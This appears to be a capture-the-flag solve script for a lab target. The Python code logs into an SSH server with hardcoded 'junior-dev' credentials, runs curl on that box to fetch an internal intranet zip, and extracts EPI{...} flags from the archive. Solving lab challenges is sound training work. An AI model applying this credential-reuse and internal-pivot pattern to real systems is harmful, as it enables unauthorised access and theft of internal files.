#!/usr/bin/env python3
import paramiko
import sys
import re
import zipfile
import io

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "junior-dev",
        "1337_PAzZW0rd"
    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    stdin, stdout, stderr = client.exec_command(
        'curl -s http://internal.ecorp.epi/files/intranet.zip'
    )
    zip_data = stdout.read()
    z = zipfile.ZipFile(io.BytesIO(zip_data))
    flags = set()
    for name in z.namelist():
        content = z.read(name).decode('utf-8', errors='replace')
        match = re.search(r"EPI\{[^}]+\}", content)
        if match:
            flags.add(match.group(0))
    for flag in flags:
        print(flag)
    client.close()

if __name__ == "__main__":
    main()
